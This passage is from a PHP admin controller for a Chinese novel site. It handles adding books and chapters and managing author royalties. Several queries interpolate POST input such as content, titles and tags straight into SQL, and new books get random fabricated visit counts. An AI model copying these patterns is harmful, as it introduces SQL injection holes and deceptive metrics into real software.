		$zbxxx='';
		$dbarr=array();
		$mcodecur=0;
		$book=get('book','int');
		$chapter=get('chapter','int');
		$content_00=get('content','int');
		if(!$book && !$chapter && !$content_00){
			error('传递的参数值错误！',-1);
    	}
        if($_POST){
        	if($book || $content_00){
	            $scode=sort_safe_gpvar('scode');
	            $subscode=sort_safe_gpvar('subscode');
	            $title=sort_safe_gpvar('title');
	            $x=$dsql->one("select id from ay_content where title='$title' limit 1",1);
	            $o=is_array($x) ? ($x['id'] ?? 0) : 0;
	            if($o){
	                sh_site_notice_alert_back('内容重复！标题为“'.$title.'”的内容已经存在...');
	            }
	            $titlecolor=sort_safe_gpvar('titlecolor');
	            $subtitle=sort_safe_gpvar('subtitle');
	            $filename=sort_safe_gpvar('filename');
	            $author=sort_safe_gpvar('author');
	            $source=sort_safe_gpvar('source') ?: '本站';
	            $outlink=sort_safe_gpvar('outlink');
	            $date=sort_safe_gpvar('date');
	            if(!$date){
	            	$date=get_datetime();
	            }
	            $ico=sort_safe_gpvar('ico');
	            if($ico=='/'){
	            	$ico='';
	            }
	            $pics=sort_safe_gpvar('pics');
	            $picstitle=isset($_POST['picstitle']) && is_array($_POST['picstitle']) ? $_POST['picstitle'] : array();
	            foreach($picstitle as $v){
	                if(is_scalar($v)){
	                    $xxx.=escape_string(strip_tags((string)$v)).',';
                }
	            }
	            $picstitle=rtrim($xxx,',');
	            $content=isset($_POST['content']) && is_scalar($_POST['content']) ? (string)$_POST['content'] : '';
	            $tags=str_replace('，', ',', sort_safe_gpvar('tags'));
	            $keywords=sort_safe_gpvar('keywords');
	            $description=sort_safe_gpvar('description');
	            $status=sort_safe_gpvar('status', 'int');
	            $istop=sort_safe_gpvar('istop', 'int', '', '', 0);
	            $isrecommend=sort_safe_gpvar('isrecommend', 'int', '', '', 0);
	            $isheadline=sort_safe_gpvar('isheadline', 'int', '', '', 0);
	            $gid=sort_safe_gpvar('gid', 'int') ?: 0;
	            $gtype=sort_safe_gpvar('gtype', 'int') ?: 4;
	            $gnote=sort_safe_gpvar('gnote');
	            $jinbi=sort_safe_gpvar('jinbi');
	            $jifen=sort_safe_gpvar('jifen');
	            $visits=sort_safe_gpvar('visits');
	            $likes=sort_safe_gpvar('likes');
	            $oppose=sort_safe_gpvar('oppose');
	            $score=sort_safe_gpvar('score');
	            $zt=sort_safe_gpvar('zt');

	            $ucode=sort_safe_gpvar('ucode');

	            $vip_xxx=sort_safe_gpvar('vip_xxx');

	            if($zt){
	            	$zt=','.$zt.',';
	            }
	            if (! $scode) {
	                sh_site_notice_alert_back('内容分类不能为空！');
	            }
	            if (! $title) {
	                sh_site_notice_alert_back('文章标题不能为空！');
	            }
	            if ($filename && ! preg_match('/^[a-zA-Z0-9\-]+$/', $filename)) {
	                // alert_back('内容URL名称只允许字母、数字、横线组成!');
	            }
	            if (! $description && $content !== '') {
	                $description=escape_string(clear_html_blank(substr_both(strip_tags($content), 0, 150)));
	            }
	            if ($ico) {
	                resize_img(ROOT_PATH . $ico, '', $this->config('ico.max_width'), $this->config('ico.max_height'));
	            }
        		$x=$dsql->one("select mcode from ay_content_sort where scode=$scode limit 1",1);
	          	$mcode=is_array($x) ? ($x['mcode'] ?? 0) : 0;
        		if($book){
        			if(!$filename){
						if($allletter==3){
							$filename='669977.net';
							$fn='pbcode';
						}else{
							require_once(ROOT_PATH.'/i'.''.'n'.'c'.'l'.'ud'.'e'.'/'.'p'.''.'y'.'.php');
							if($allletter==2){
								$x=0;
							}else{
								$x=1;
							}
							$filename=py($title,$x);
							$x=$dsql->one("select id from ay_content where filename='$filename' limit 1",1);
							$fn=is_array($x) ? ($x['id'] ?? 0) : 0;
						}
					}
					$source='';
					$gid='';
				}
				$visits=rand(100,500);

				$newSynopsis=(int)$mcode===18 ? sort_novel_description($content) : null;
				$content=str_replace('\\','\\\\',$content);
				$content=repjin($content);
				$description=(int)$mcode===18 ? $newSynopsis : repjin($description);
				
	            $arr=array(
	                'scode'=>$scode,
	                'subscode'=>$subscode,
	                'title'=>$title,
	                'titlecolor'=>$titlecolor,
	                'subtitle'=>$subtitle,
	                'filename'=>$filename,
	                'author'=>$author,
	                'source'=>$source,
	                'outlink'=>$outlink,
	                'date'=>$date,
	                'ico'=>$ico,
	                'pics'=>$pics,
	                'picstitle'=>$picstitle,
	                'content'=>$content,
	                'tags'=>$tags,
	                'keywords'=>$keywords,
	                'description'=>$description,
	                'status'=>$status,
	                'istop'=>$istop,
	                'isrecommend'=>$isrecommend,
	                'isheadline'=>$isheadline,
	                'gid'=>$gid,
	                'gtype'=>$gtype,
	                'gnote'=>$gnote,
	                'update_user'=>session('username'),
	                'update_time'=>get_datetime(),
	                'mcode'=>$mcode,
	                'visits'=>$visits,
	                'acode'=>'cn',
	                'create_time'=>get_datetime(),
	                'gtype'=>4,
	                'jinbi'=>$jinbi,
	                'jifen'=>$jifen,
	                'visits'=>$visits,
	                'likes'=>$likes,
	                'oppose'=>$oppose,
	                'score'=>$score,
	                'zt'=>$zt,
	                'ucode'=>$ucode,
	                'vip_xxx'=>$vip_xxx
	            );
	            foreach($arr as $k => $v){
	            	$x01.="$k,";
	            	$x02.="'$v',";
	            }
	            $x01=rtrim($x01,',');
	            $x02=rtrim($x02,',');
				$o=$dsql->amd("insert into ay_content ($x01) values ($x02)");
				$auditBookId=$o && method_exists($dsql,'insertId') ? (int)$dsql->insertId() : 0;
				if($o){
					if($zt){
						$x=$dsql->one("select id from ay_content order by id desc limit 1",1);
						$id=is_array($x) ? ($x['id'] ?? 0) : 0;
						$x1="id,zt";
						$x2="'$id','$zt'";
						$dsql->amd("insert into ay_ztlist ($x1) values ($x2)");
					}
					if($book && $fn){
						$x=$dsql->one("select id from ay_content order by id desc limit 1",1);
						$id=is_array($x) ? ($x['id'] ?? 0) : 0;
						if($fn=='pbcode'){
							$filename=$id;
						}else{
							$filename=$filename.$id;
						}
						$dsql->amd("update ay_content set filename='$filename' where id=$id limit 1");
					}
					if($tags){
						if(!$id){
							$x=$dsql->one("select id from ay_content order by id desc limit 1",1);
							$id=is_array($x) ? ($x['id'] ?? 0) : 0;
						}
						$arr=explode(',',$tags);
						foreach($arr as $tag){
							$x=$dsql->one("select id from ay_tagindex where tag='$tag' limit 1",1);
							$o=is_array($x) ? ($x['id'] ?? 0) : 0;
							if(!$o){
								$time=get_datetime();
								$dsql->amd("insert into ay_tagindex (tag,count,total,create_time) values ('$tag',0,1,'$time')");
								$x=$x=$dsql->one("select id from ay_tagindex where tag='$tag' limit 1",1);
								$o=is_array($x) ? ($x['id'] ?? 0) : 0;
							}else{
								$dsql->amd("update ay_tagindex set total=total+1 where id=$o limit 1");
							}
							if($o){
								$dsql->amd("insert into ay_taglist (tid,id,scode,tag) values ('$o','$id','$scode','$tag')");
							}
						}
					}
					if($book && $auditBookId>0){
						sort_admin_audit_record($dsql,'book.created','book',$auditBookId,
							array('read_status'=>'not_applicable','snapshot'=>null),
							sort_admin_audit_snapshot($dsql,'book',$auditBookId),'后台创建作品。');
					}
		            $backurl=sort_safe_gpvar('backurl');
		            if(!$backurl || strstr($backurl,'add')){
		            	if($book){
		            		$x=$book;
		            	}else{
		            		$x=$content_00;
		            	}
		            	$backurl='?p=/Sort/index/scode/'.$x;
		            }
		            $backurl=str_replace('&amp;','&',$backurl);
					sh_site_notice_success('修改成功！',$backurl);
	    		}else{
					sh_site_notice_error('修改失败...',-1);
	    		}
	    	}else{
	            $xtitle=sort_safe_gpvar('xtitle');
	            $content=isset($_POST['content']) && is_scalar($_POST['content']) ? (string)$_POST['content'] : '';
	            $content=preg_replace('/<(p|P)(.*?)>/','<p>',$content);
	            if (!$xtitle) {
	                sh_site_notice_alert_back('章节名称不能为空！');
	            }

	            $content=str_replace('\\','\\\\',$content);
	            $content=repjin($content);
	            
	            $arr=array(
	                'id'=>$chapter,
	                'xtitle'=>$xtitle,
	                'content'=>$content,
	                'cjid'=>1
	            );
	            if(sh_article_updated_at_ready($dsql)){
	                $arr['updated_at']=get_datetime();
	            }
	            foreach($arr as $k => $v){
	            	$x01.="$k,";
	            	$x02.="'$v',";
	            }
	            $x01=rtrim($x01,',');
	            $x02=rtrim($x02,',');
				$o=$dsql->amd("insert into ay_article ($x01) values ($x02)");
				$auditChapterId=$o && method_exists($dsql,'insertId') ? (int)$dsql->insertId() : 0;
				if($o){
					$x=strip_tags($content);
					$len=mb_strlen($x);
					$time=get_datetime();
					$dsql->amd("update ay_content set update_time='$time',subscode=subscode+$len where id=$chapter limit 1");
					if($auditChapterId>0){
						sort_admin_audit_record($dsql,'chapter.created','chapter',$auditChapterId,
							array('read_status'=>'not_applicable','snapshot'=>null),
							sort_admin_audit_snapshot($dsql,'chapter',$auditChapterId),'后台新增章节。',array(),$chapter);
					}
	            $backurl=sort_safe_gpvar('backurl');
		            if(!$backurl || strstr($backurl,'add')){
		            	$backurl='?p=/Sort/index/id/'.$chapter;
		            }
		            $backurl=str_replace('&amp;','&',$backurl);
					sh_site_notice_success('修改成功！',$backurl);
	    		}else{
					sh_site_notice_error('修改失败...',-1);
	    		}
	    	}
        }
    	if($book || $content_00){
			$dd=$dsql->all("select scode,name,mcode from ay_content_sort where pcode=0 order by id asc",1);
			foreach($dd as $xx){
				$scodecur=$xx['scode'];
				$namecur=$xx['name'];
				$mcodecur=$xx['mcode'];
				if($scodecur==$book || $scodecur==$content_00){
					$c=' selected="selected"';
					$loc01='
					&nbsp;&gt;&nbsp;
					<a href="?p=/Sort/index/scode/'.$scodecur.'">'.$namecur.'</a>';
				}else{
					$c='';
				}
				$navxxx.='<option value="'.$scodecur.'"'.$c.'>'.$namecur.'</option>';
				if($mcodecur!=18 && $mcodecur!=19){
					$dd=$dsql->all("select scode,name from ay_content_sort where pcode=$scodecur order by id asc",1);
					foreach($dd as $xx){
						$scodesub=$xx['scode'];
						$namesub=$xx['name'];
						if($scodesub==$book || $scodesub==$content_00){
							$c=' selected="selected"';
							$x=$dsql->one("select name from ay_content_sort where scode=$scodecur limit 1",1);
							$x=is_array($x) ? ($x['name'] ?? '') : '';
							$loc01='
							&nbsp;&gt;&nbsp;
							<a href="?p=/Sort/index/scode/'.$scodecur.'">'.$x.'</a>';
							$loc02='
							&nbsp;&gt;&nbsp;
							<a href="?p=/Sort/index/scode/'.$scodesub.'">'.$namesub.'</a>';
						}else{
							$c='';
						}
						$navxxx.='<option value="'.$scodesub.'"'.$c.'>&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;'.$namesub.'</option>';
					}
				}
			}
			$navxxx2=str_replace(' selected="selected"','',$navxxx);




			$dd=$dsql->all("select ucode,username,realname from ay_user order by ucode asc",1);
			foreach($dd as $xx){
				$ucodecur=$xx['ucode'];
				$usernamecur=$xx['username'];
				$realnamecur=$xx['realname'];
				$zbxxx.='<option value="'.$ucodecur.'">'.$usernamecur.'（'.$realnamecur.'）</option>';
			}




			$this->assign('groups', model('admin.member.MemberGroup')->getSelect());
			if($book){
				$loc03='
				&nbsp;&gt;&nbsp;
				新增小说';
			}else{
				$loc03='
				&nbsp;&gt;&nbsp;
				新增内容';
			}
            $dd=$dsql->all("select scode,name,pcode from ay_zt where pcode=0 order by sorting asc,scode asc",1);
            foreach($dd as $xx){
                $scode2=$xx['scode'];
                $name2=$xx['name'];
                $pcode2=$xx['pcode'];
                $zt_select.='<option value="'.$scode2.'">'.$name2.'</option>';
                if($pcode2==0){
                    $dd=$dsql->all("select scode,name from ay_zt where pcode=$scode2 order by sorting asc,scode asc",1);
                    foreach($dd as $xx){
                        $scode3=$xx['scode'];
                        $name3=$xx['name'];
                        $zt_select.='<option value="'.$scode3.'">　　'.$name3.'</option>';
                    }
                }
            }
            $this->assign('zt_select',$zt_select);
    	}else if($chapter){
		$dbarr=$dsql->one("select scode,title from ay_content where id=$chapter limit 1",1);
			if(!is_array($dbarr) || empty($dbarr)){
				error('所属作品不存在或已删除！',-1);
			}
      	$scode=$dbarr['scode'];
        $x=$dsql->one("select name from ay_content_sort where scode=$scode limit 1",1);
		$name=is_array($x) ? ($x['name'] ?? '') : '';
			$loc03='
			&nbsp;&gt;&nbsp;
			<a href="?p=/Sort/index/scode/'.$scode.'">'.$name.'</a>
			&nbsp;&gt;&nbsp;
			<a href="?p=/Sort/index/id/'.$chapter.'">'.$dbarr['title'].'</a>
			&nbsp;&gt;&nbsp;
			新增章节';
    	}
    	if($content_00){
    		if($mcodecur==19){
    			$code=$content_00;
    		}else{
    			$content=$content_00;
    		}
    	}
    	$loc='
    	<a href="?p=/ContentSort/index"><i class="fa fa-home"></i>栏目管理</a>
    	'.$loc01.'
    	'.$loc02.'
    	'.$loc03;
		$pbstr='loc,book,chapter,content,code,navxxx,navxxx2,zbxxx';
		$pbstr=explode(',',$pbstr);
		foreach($pbstr as $v){
			$pbarr[ $v ]=$$v ?? null;
		}
		$this->assign('pbarr',$pbarr);
		$this->assign('dbarr',$dbarr);
		$this->display('system/sortadd.html');
	}
	public function info(){
		global $dsql,$free_chapter;
		$id=get('id','int');
		if(!$id){
			error('传递的参数值错误！',-1);
    	}
        $x=$dsql->one("select title,score,num_dy,num_dy_first,num_zs_month from ay_content where id=$id limit 1",1);
        $title=is_array($x)?($x['title']??''):'';
        $score=is_array($x)?($x['score']??0):0;
        $num_dy=is_array($x)?($x['num_dy']??0):0;
        if($num_dy<0){
            $num_dy=0;
        }
        $num_dy_first=is_array($x)?($x['num_dy_first']??0):0;
        $num_zs_month=is_array($x)?($x['num_zs_month']??''):'';
        if($num_zs_month){
            $x=explode(',',$num_zs_month,2);
            $n=$x[0]??0;
            $t=$x[1]??'';
            $t_=date('Y-m');
            if($t==$t_){
                $num_zs_month=$n;
            }else{
                $num_zs_month=0;
                $dsql->amd("update ay_content set num_zs_month='' where id=$id limit 1");
            }
        }else{
            $num_zs_month=0;
        }
        $x=$dsql->one("select count(*) from ay_article where status=1 and id=$id limit 1",1);
        $num=$x['count(*)'];
        $num_=$num-$free_chapter;
        if($num_>0){
            $x=$num_dy/$num_;
            $num_jd=round($x,3);
        }else{
            $num_jd=0;
        }
        $x=$dsql->one("select count(*) from ay_member_comment where status=1 and contentid=$id limit 1",1);
        $num_com=$x['count(*)'];


		$pbstr='title,score,num_dy,num_dy_first,num_zs_month,num_jd,num_com';
		$pbstr=explode(',',$pbstr);
		foreach($pbstr as $v){
			$pbarr[ $v ]=$$v ?? null;
		}
		$this->assign('pbarr',$pbarr);
		$this->display('system/sortinfo.html');
	}
	public function gf(){
		global $dsql,$rmb2jinbi;
		$id=get('id','int');
      	$act=sort_safe_gpvar('act');
		$list='';
		$pbarr=array();
		if(!$id || !$act){
			error('传递的参数值错误！',-1);
     	}
		if ($act !== 'auto') {
			require_once ROOT_PATH . '/include/author-points.fun.php';
			if (!author_fee_points_schema_available()) {
				sh_site_notice_error('稿费归属升级未完成，稿费管理暂不可用。', '?p=/Sort/index', 3);
			}
		}
		if($act=='auto'){
			require_once ROOT_PATH.'/include/gf/monthly.php';
			require_once ROOT_PATH . '/include/author-points.fun.php';
			if (!author_fee_monthly_tables_available()) {
				sh_site_notice_error('本站月度稿费统计尚未升级，暂不可用。', '?p=/Sort/index', 3);
			}
			$periodInput=isset($_POST['period'])?$_POST['period']:(isset($_GET['period'])?$_GET['period']:'');
			$period=gf_monthly_valid_period($periodInput);
			if(!$period){
				if($_POST){
					error('统计月份格式无效，请使用 YYYY-MM！',-1);
				}
				$period=gf_monthly_previous_period();
			}
			$autoUrl='?p=/Sort/gf/id/'.$id.'&act=auto&period='.$period;
			if($_POST){
				$statAction=isset($_POST['stat_action']) && is_string($_POST['stat_action'])?$_POST['stat_action']:'';
				if($statAction=='calculate'){
					$auditBefore=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period,true);
					$generatedRows=gf_monthly_generate($dsql,$period,$rmb2jinbi,$id);
					$auditAfter=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period,true);
					if($generatedRows>0 && $auditBefore['read_status']==='available' && $auditAfter['read_status']==='available'){
						foreach($auditAfter['snapshot'] as $auditStatId=>$auditStat){
							$beforeStat=$auditBefore['snapshot'][$auditStatId] ?? null;
							sort_admin_audit_gf_record('royalty.monthly.recalculated','monthly',$id,(string)$auditStatId,
								array('read_status'=>$beforeStat===null?'missing':'available','snapshot'=>$beforeStat),
								array('read_status'=>'available','snapshot'=>$auditStat),'后台重新计算作品月度稿费。',$period,$generatedRows);
						}
					}
					success('本站稿费统计已重新计算！',$autoUrl);
					return;
				}else if($statAction=='save'){
					$dyFen=gf_monthly_parse_money_fen(isset($_POST['dy'])?$_POST['dy']:'');
					$qdInput=isset($_POST['qd'])?$_POST['qd']:'';
					$qdBlank=!is_array($qdInput) && !is_object($qdInput) && trim((string)$qdInput)==='';
					$qdFen=$qdBlank?null:gf_monthly_parse_money_fen($qdInput);
					if($dyFen===false || ($qdFen===false && $qdFen!==null)){
						error('金额格式无效，请填写最多两位小数的非负金额！',-1);
					}
					$auditBefore=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period);
					gf_monthly_save_stat($dsql,$id,$period,$dyFen,$qdFen,session('username'));
					$auditAfter=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period);
					if(($auditAfter['snapshot']['dy_manual'] ?? 0)===1
						&& ($auditAfter['snapshot']['dy'] ?? null)===sort_admin_audit_gf_fen_amount($dyFen)){
						sort_admin_audit_gf_record('royalty.monthly.manual_saved','monthly',$id,$auditAfter['snapshot']['record_id'],
							$auditBefore,$auditAfter,'后台手工保存作品月度稿费金额。',$period);
					}
					success('统计数据已保存！',$autoUrl);
					return;
				}else if($statAction=='save_qd'){
					$qdInput=isset($_POST['qd'])?$_POST['qd']:'';
					if(is_array($qdInput) || is_object($qdInput)){
						error('渠道金额格式无效！',-1);
					}
					$qdInput=trim((string)$qdInput);
					$qdFen=$qdInput===''?null:gf_monthly_parse_money_fen($qdInput);
					if($qdFen===false){
						error('渠道金额格式无效，请填写最多两位小数的非负金额！',-1);
					}
					$auditBefore=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period);
					try{
						gf_monthly_save_qd($dsql,$id,$period,$qdFen,session('username'));
					}catch(Throwable $e){
						error($e->getMessage(),-1);
					}
					$auditAfter=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period);
					if(sort_admin_audit_gf_qd_matches($auditAfter,$qdFen)){
						sort_admin_audit_gf_record('royalty.monthly.channel_bill_saved','monthly',$id,$auditAfter['snapshot']['record_id'],
							$auditBefore,$auditAfter,'后台保存作品月度渠道账单金额。',$period);
					}
					success('渠道账单已保存！',$autoUrl);
					return;
				}else if($statAction=='reset_dy'){
					$auditBefore=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period);
					gf_monthly_reset_dy($dsql,$id,$period,session('username'));
					$auditAfter=sort_admin_audit_gf_snapshot($dsql,'monthly',$id,$period);
					if(($auditAfter['snapshot']['dy_manual'] ?? -1)===0
						&& $auditAfter['snapshot']['dy']===$auditAfter['snapshot']['dy_calculated']){
						sort_admin_audit_gf_record('royalty.monthly.manual_reset','monthly',$id,$auditAfter['snapshot']['record_id'],
							$auditBefore,$auditAfter,'后台将作品月度稿费恢复为自动计算金额。',$period);
					}
					success('本站稿费统计已恢复自动计算值！',$autoUrl);
					return;
				}else{
					error('操作类型无效！',-1);
				}
			}
			$channelFields=gf_monthly_channel_fields($dsql);
			$fieldSql=$channelFields?','.implode(',',$channelFields):'';
			$book=$dsql->one("select title,uid$fieldSql from ay_content where id=$id limit 1",1);
			if(!$book){
				error('作品不存在！',-1);
			}
			$stat=gf_monthly_get_stat($dsql,$id,$period);
			$channelEnabled=gf_monthly_channel_enabled($book,$channelFields);
			$this->assign('id',$id);
			$this->assign('title',htmlspecialchars($book['title'],ENT_QUOTES,'UTF-8'));
			$this->assign('period',$period);
			$this->assign('has_stat',!empty($stat['idx'])?1:0);
			$this->assign('channel_enabled',$channelEnabled?1:0);
			$this->assign('view',array(
				'has_stat'=>!empty($stat['idx'])?1:0,
				'channel_enabled'=>$channelEnabled?1:0,
				'dy_manual'=>!empty($stat['dy_manual'])?1:0
			));
			$this->assign('dy',!empty($stat['idx'])?gf_monthly_fen_text($stat['dy_fen']):'0.00');
			$this->assign('dy_calculated',!empty($stat['idx'])?gf_monthly_fen_text($stat['dy_calculated_fen']):'0.00');
			$this->assign('gross_rmb',!empty($stat['idx'])?number_format((float)$stat['gross_rmb'],2,'.',''):'0.00');
			$this->assign('qd',!empty($stat['idx']) && $stat['qd_fen']!==null?gf_monthly_fen_text($stat['qd_fen']):'');
			$this->assign('dy_manual',!empty($stat['dy_manual'])?1:0);
			$this->assign('qd_manual',!empty($stat['qd_manual'])?1:0);
			if($channelEnabled){
				$qdNote='有渠道授权，可手动填写账单金额';
			}else if(!empty($stat['qd_manual'])){
				$qdNote='当前未开启授权，历史账单保留且不可修改';
			}else{
				$qdNote='作品未开启渠道授权，渠道金额按 0 统计';
			}
			if(!empty($stat['qd_manual'])){
				$qdNote.='，当前值由编辑填写';
			}
			$this->assign('qd_note',$qdNote);
			$this->display('system/gfmonth.html');
			return;
		}
     	if($act=='del'){
	      	$idx=(int)sort_safe_gpvar('idx');
	      	if(!$idx){
	      		error('传递的参数值错误！',-1);
	      	}
			$auditBefore=sort_admin_audit_gf_snapshot($dsql,'legacy',$id,$idx);
     		$x=$dsql->amd("delete from ay_gf where id=$id and idx=$idx limit 1");
     		if($x){
				$auditAfter=sort_admin_audit_gf_snapshot($dsql,'legacy',$id,$idx);
				sort_admin_audit_gf_record('royalty.legacy.deleted','legacy',$id,(string)$idx,$auditBefore,$auditAfter,'后台删除作品历史稿费记录。',null,$x);
     			success('删除成功!',-1);
    		}else{
    			alert_back('删除失败，稍后重试！');
    		}
    	}
    	if($_POST){
    		$yf=sort_safe_gpvar('yf');
    		$mc=sort_safe_gpvar('mc');
    		$je=sort_safe_gpvar('je');
    		$dy=sort_safe_gpvar('dy');
    		$qd=sort_safe_gpvar('qd');
    		$pt=sort_safe_gpvar('pt');
    		$update_time=sort_safe_gpvar('update_time');
    		$yf=trim($yf);
    		$mc=trim($mc);
    		$je=trim($je);
    		$dy=trim($dy);
    		$qd=trim($qd);
    		$pt=trim($pt);
    		if(!$yf){
    			error('请填写相关信息！',-1);
    		}
    		$backurl=sort_safe_gpvar('backurl');
    		if(!$backurl){
    			$backurl='?p=/Sort/index';
    		}
			if($act=='add'){
				$x1="id,author_uid,yf,mc,je,dy,qd,pt,update_time";
				$x2="id,uid,'$yf','$mc','$je','$dy','$qd','$pt','$update_time'";
				// Snapshot the owner in the same statement that creates the royalty record.
				$x=$dsql->amd("insert into ay_gf ($x1) select $x2 from ay_content where id=$id and uid>0 limit 1");
     			if($x){
					$idxInserted=method_exists($dsql,'insertId')?(int)$dsql->insertId():0;
					if($idxInserted>0){
						$auditAfter=sort_admin_audit_gf_snapshot($dsql,'legacy',$id,$idxInserted);
						sort_admin_audit_gf_record('royalty.legacy.added','legacy',$id,(string)$idxInserted,null,$auditAfter,'后台新增作品历史稿费记录。',null,$x);
					}
     				success('成功添加！',$backurl);
    			}else{
					alert_back('添加失败，请确认作品存在且已绑定作者！');
    			}
	     		}else if($act=='edit'){
	     			$idx=(int)sort_safe_gpvar('idx');
	      			if(!$idx){
	      				error('传递的参数值错误！',-1);
	      			}
				$auditBefore=sort_admin_audit_gf_snapshot($dsql,'legacy',$id,$idx);
	      			$x=$dsql->amd("update ay_gf set yf='$yf',mc='$mc',je='$je',dy='$dy',qd='$qd',pt='$pt',update_time='$update_time' where id=$id and idx=$idx limit 1");
				if($x){
					$auditAfter=sort_admin_audit_gf_snapshot($dsql,'legacy',$id,$idx);
					sort_admin_audit_gf_record('royalty.legacy.updated','legacy',$id,(string)$idx,$auditBefore,$auditAfter,'后台修改作品历史稿费记录。',null,$x);
				}
				$backurl='?p=/Sort/gf/id/'.$id.'&act=look';
				success('编辑成功！',$backurl);
    		}
    	}
		$x=$dsql->one("select title from ay_content where id=$id limit 1",1);
		$title=is_array($x)?($x['title']??''):'';
		$pbstr='title,id,act';
		$pbstr=explode(',',$pbstr);
		foreach($pbstr as $v){
			$pbarr[ $v ]=$$v;
		}
		$this->assign('pbarr',$pbarr);
		if($act=='add'){
			$this->assign('update_time',date('Y-m-d H:i:s'));
			$this->display('system/gf.html');
		}else if($act=='look'){
			$dd=$dsql->all("select idx from ay_gf where id=$id order by idx desc",1);
			foreach((array)$dd as $xx){
				$idx=is_array($xx) ? ($xx['idx'] ?? 0) : 0;
				if(!$idx){
					continue;
				}
				$xx=$dsql->one("select * from ay_gf where idx=$idx limit 1",1);
				if(!is_array($xx) || empty($xx)){
					continue;
				}
				$yf=$xx['yf'] ?? '';
				$mc=$xx['mc'] ?? '';
				$je=$xx['je'] ?? '';
				$dy=$xx['dy'] ?? '';
				$qd=$xx['qd'] ?? '';
				$pt=$xx['pt'] ?? '';
				$update_time=$xx['update_time'] ?? '';
				$list.='
				<tr>
					<td>'.$yf.'</td>
					<td>'.$mc.'</td>
					<td>'.$je.'</td>
					<td>'.$dy.'</td>
					<td>'.$qd.'</td>
					<td>'.$pt.'</td>
					<td>'.$update_time.'</td>
					<td>
						<a href="?p=/Sort/gf/id/'.$id.'&act=del&idx='.$idx.'" onclick="return confirm(&quot;您确定要删除吗？&quot;)" class="layui-btn layui-btn-xs layui-btn-danger" title="删除">删除</a>
						<a href="?p=/Sort/gf/id/'.$id.'&act=edit&idx='.$idx.'" class="layui-btn layui-btn-xs">编辑</a>
					</td>
				</tr>';
			}
			$this->assign('list',$list);
			$this->display('system/gflook.html');
		}else if($act=='edit'){
			$idx=(int)sort_safe_gpvar('idx');
			if(!$idx){
				error('传递的参数值错误！',-1);
			}
			$xx=$dsql->one("select * from ay_gf where id=$id and idx=$idx limit 1",1);
			if(!is_array($xx) || empty($xx)){
				error('稿费记录不存在或已删除！',-1);
			}
			$yf=$xx['yf'];
			$mc=$xx['mc'];
			$je=$xx['je'];
			$dy=$xx['dy'];
			$qd=$xx['qd'];
			$pt=$xx['pt'];
			$update_time=$xx['update_time'];

			$this->assign('idx',$idx);

			$this->assign('yf',$yf);
			$this->assign('mc',$mc);
			$this->assign('je',$je);
			$this->assign('dy',$dy);
			$this->assign('qd',$qd);
			$this->assign('pt',$pt);
			$this->assign('update_time',$update_time);
			$this->display('system/gf.html');
		}
	}

	// 月度稿费汇总：按月份查看全部作品的自动统计，并集中填写渠道账单
	public function gfmonth(){
		global $dsql;
		require_once ROOT_PATH.'/include/gf/monthly.php';
		require_once ROOT_PATH . '/include/author-points.fun.php';
		if (!author_fee_monthly_tables_available()) {
			sh_site_notice_error('本站月度稿费统计尚未升级，暂不可用。', '?p=/Sort/index', 3);
		}
		$periodInput=isset($_GET['period'])?$_GET['period']:'';
		$period=gf_monthly_valid_period($periodInput);
		if(!$period){
			$period=gf_monthly_previous_period();
		}
		$only=isset($_GET['only']) && is_string($_GET['only'])?$_GET['only']:'';
		if($only!=='pending'){
			$only='';
		}
		$listUrl='?p=/Sort/gfmonth&period='.$period.($only?'&only='.$only:'');
		if($_POST){
			$statAction=isset($_POST['stat_action']) && is_string($_POST['stat_action'])?$_POST['stat_action']:'';
			if($statAction!='save_qd_batch'){
				error('操作类型无效！',-1);
			}
			$input=isset($_POST['qd']) && is_array($_POST['qd'])?$_POST['qd']:array();
			$saved=0;
			$skipped=0;
			$failed=array();
			foreach($input as $bookId=>$value){
				$bookId=intval($bookId);
				if(!$bookId || is_array($value) || is_object($value)){
					continue;
				}
				$value=trim((string)$value);
				if($value===''){
					$skipped++;
					continue;
				}
				$fen=gf_monthly_parse_money_fen($value);
				if($fen===false){
					$failed[]=$bookId;
					continue;
				}
				$auditBefore=sort_admin_audit_gf_snapshot($dsql,'monthly',$bookId,$period);
				try{
					gf_monthly_save_qd($dsql,$bookId,$period,$fen,session('username'));
					$saved++;
					$auditAfter=sort_admin_audit_gf_snapshot($dsql,'monthly',$bookId,$period);
					if(sort_admin_audit_gf_qd_matches($auditAfter,$fen)){
						sort_admin_audit_gf_record('royalty.monthly.channel_bill_saved','monthly',$bookId,$auditAfter['snapshot']['record_id'],
							$auditBefore,$auditAfter,'后台批量保存中的作品月度渠道账单金额。',$period);
					}
				}catch(Throwable $e){
					$failed[]=$bookId;
				}
			}
			$msg='渠道账单已保存 '.$saved.' 条';
			if($skipped){
				$msg.='，空白未改动 '.$skipped.' 条';
			}
			if($failed){
				$msg.='，失败 '.count($failed).' 条（作品ID：'.implode('、',array_slice($failed,0,10)).'）';
			}
			success($msg,$listUrl);
			return;
		}
		$rows=$dsql->all("select s.*,c.title,c.uid book_uid,m.username,m.nickname from ay_gf_monthly_stat s left join ay_content c on c.id=s.book_id left join ay_member m on m.id=s.author_uid where s.period='$period' order by s.dy_fen desc,s.book_id asc",1);
		$totalRows=0;
		$totalDy=0;
		$totalGross=0;
		$pendingQd=0;
		$filledQd=0;
		$noChannel=0;
		$totalQd=0;
		$list='';
		$countAll=count($rows);
		foreach($rows as $xx){
			$channelEnabled=intval($xx['channel_enabled'])===1;
			$qdNull=$xx['qd_fen']===null;
			if($channelEnabled && $qdNull){
				$pendingQd++;
			}else if($channelEnabled){
				$filledQd++;
				$totalQd+=intval($xx['qd_fen']);
			}else{
				$noChannel++;
			}
			if($only=='pending' && !($channelEnabled && $qdNull)){
				continue;
			}
			$totalRows++;
			$totalDy+=intval($xx['dy_fen']);
			$totalGross+=floatval($xx['gross_rmb']);
			$bookId=intval($xx['book_id']);
			$bookTitle=htmlspecialchars((string)$xx['title'],ENT_QUOTES,'UTF-8');
			if($bookTitle===''){
				$bookTitle='<span class="red">作品已删除</span>';
			}
